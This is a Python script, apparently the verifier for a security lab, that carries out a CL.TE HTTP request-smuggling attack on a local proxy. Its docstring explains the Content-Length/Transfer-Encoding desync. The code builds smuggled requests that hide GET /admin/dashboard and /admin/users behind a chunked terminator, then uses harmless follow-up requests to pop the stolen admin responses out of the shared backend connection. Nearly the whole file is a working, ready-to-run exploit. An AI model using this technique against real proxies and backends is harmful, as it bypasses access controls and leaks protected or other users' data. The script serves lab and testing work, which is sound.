#!/usr/bin/env python3
"""
Drives a real CL.TE (front-end Content-Length / back-end Transfer-
Encoding) HTTP request-smuggling attack against frontproxy on
127.0.0.1:80, exactly the bug documented in frontproxy's own app.py
module docstring, and prints the two stolen /admin/* responses it
recovers along the way.

Run on the guest itself (over loopback), uploaded by verify.sh --
raw socket framing control like this is awkward to express as a
shell one-liner, and the three-levels-of-shell-quoting problem this
project has hit before with inline-code escapes is exactly what
pushing this into its own file avoids.

How it works (see frontproxy/app.py and admin-api/app.py's own
docstrings for the full mechanism): frontproxy decides a request's
body length PURELY from Content-Length, then forwards the raw bytes
verbatim to admin-api over one shared, reused backend connection.
admin-api genuinely honors Transfer-Encoding: chunked when present,
ignoring Content-Length. A request carrying BOTH headers, whose
Content-Length body is a complete "0\\r\\n\\r\\n" chunked terminator
plus a second, fully-formed HTTP request appended after it, is read
by frontproxy as one opaque blob (just bytes, by Content-Length) but
parsed by admin-api as TWO separate pipelined requests (the chunked
body ends at the terminator; the leftover bytes are the next
request). admin-api answers both; frontproxy only ever reads back
ONE response per request it forwards, so the second (smuggled)
response is left sitting, unread, in the shared backend connection's
buffer -- to be handed to whichever later, unrelated request happens
to trigger the next read. Two plain harmless follow-up requests,
sent after two smuggle requests queued back to back, are enough to
pop both stolen /admin/* responses out in order (see the comment
by SEQUENCE below for the exact bookkeeping).
"""
import socket

HOST = "127.0.0.1"
PORT = 80


class Conn:
    def __init__(self, host, port):
        self.sock = socket.create_connection((host, port), timeout=10)
        self.buf = b""

    def _recv_more(self):
        chunk = self.sock.recv(65536)
        if not chunk:
            raise EOFError("connection closed by frontproxy")
        self.buf += chunk

    def send(self, data: bytes):
        self.sock.sendall(data)

    def read_response(self):
        while b"\r\n\r\n" not in self.buf:
            self._recv_more()
        head, _, self.buf = self.buf.partition(b"\r\n\r\n")
        lines = head.split(b"\r\n")
        status_line = lines[0].decode("latin-1")
        headers = {}
        for line in lines[1:]:
            if b":" in line:
                k, _, v = line.partition(b":")
                headers[k.strip().lower().decode()] = v.strip().decode("latin-1")
        length = int(headers.get("content-length", "0"))
        while len(self.buf) < length:
            self._recv_more()
        body, self.buf = self.buf[:length], self.buf[length:]
        return status_line, headers, body


def smuggle_request(inner: bytes) -> bytes:
    chunked_body = b"0\r\n\r\n" + inner
    head = (
        f"POST /internal/ping HTTP/1.1\r\n"
        f"Host: x\r\n"
        f"Content-Length: {len(chunked_body)}\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"Connection: keep-alive\r\n\r\n"
    ).encode("latin-1")
    return head + chunked_body


HARMLESS = b"GET /internal/ping HTTP/1.1\r\nHost: x\r\nConnection: keep-alive\r\n\r\n"
INNER_DASHBOARD = b"GET /admin/dashboard HTTP/1.1\r\nHost: x\r\nConnection: keep-alive\r\n\r\n"
INNER_USERS = b"GET /admin/users HTTP/1.1\r\nHost: x\r\nConnection: keep-alive\r\n\r\n"


def main():
    conn = Conn(HOST, PORT)

    # SEQUENCE (backlog bookkeeping -- see module docstring): each
    # smuggle request makes admin-api generate ONE EXTRA response that
    # frontproxy never reads for itself, so the backlog grows by one
    # response every time we smuggle, and shrinks by one every plain
    # request's own read steals the OLDEST still-unread response.
    # Starting from an empty backlog:
    #   S1 (smuggle dashboard): backlog 0 -> 2, our own read of S1's
    #     reply drains 1 -> backlog 1 (dashboard's response still queued)
    #   S2 (smuggle users):     backlog 1 -> 3, our own read of S2's
    #     reply drains the OLDEST entry, which is dashboard's response
    #     -> flag 4 comes back here. backlog -> 2
    #   D1 (harmless):          backlog 2 -> 3, read drains S2's own
    #     outer reply (discarded) -> backlog 2
    #   D2 (harmless):          backlog 2 -> 3, read drains users'
    #     response -> flag 5 comes back here. backlog -> 2 (steady
    #     state -- one more harmless request would be needed per
    #     further smuggle round, which this box doesn't need).
    conn.send(smuggle_request(INNER_DASHBOARD))
    conn.read_response()  # S1's own outer reply -- discarded

    conn.send(smuggle_request(INNER_USERS))
    _status2, _headers2, body2 = conn.read_response()
    # latin-1 round-trips every byte value losslessly, so this stays a
    # plain text print() -- mixing that with a raw sys.stdout.buffer
    # write here previously caused the two to interleave out of order
    # (separate buffers, no shared flush ordering), confirmed directly
    # against a local test instance before this fix.
    print("DASHBOARD_RESPONSE_START")
    print(body2.decode("latin-1"))
    print("DASHBOARD_RESPONSE_END")

    conn.send(HARMLESS)
    conn.read_response()  # stale outer reply from S2 -- discarded

    conn.send(HARMLESS)
    _status4, _headers4, body4 = conn.read_response()
    print("USERS_RESPONSE_START")
    print(body4.decode("latin-1"))
    print("USERS_RESPONSE_END")


if __name__ == "__main__":
    main()
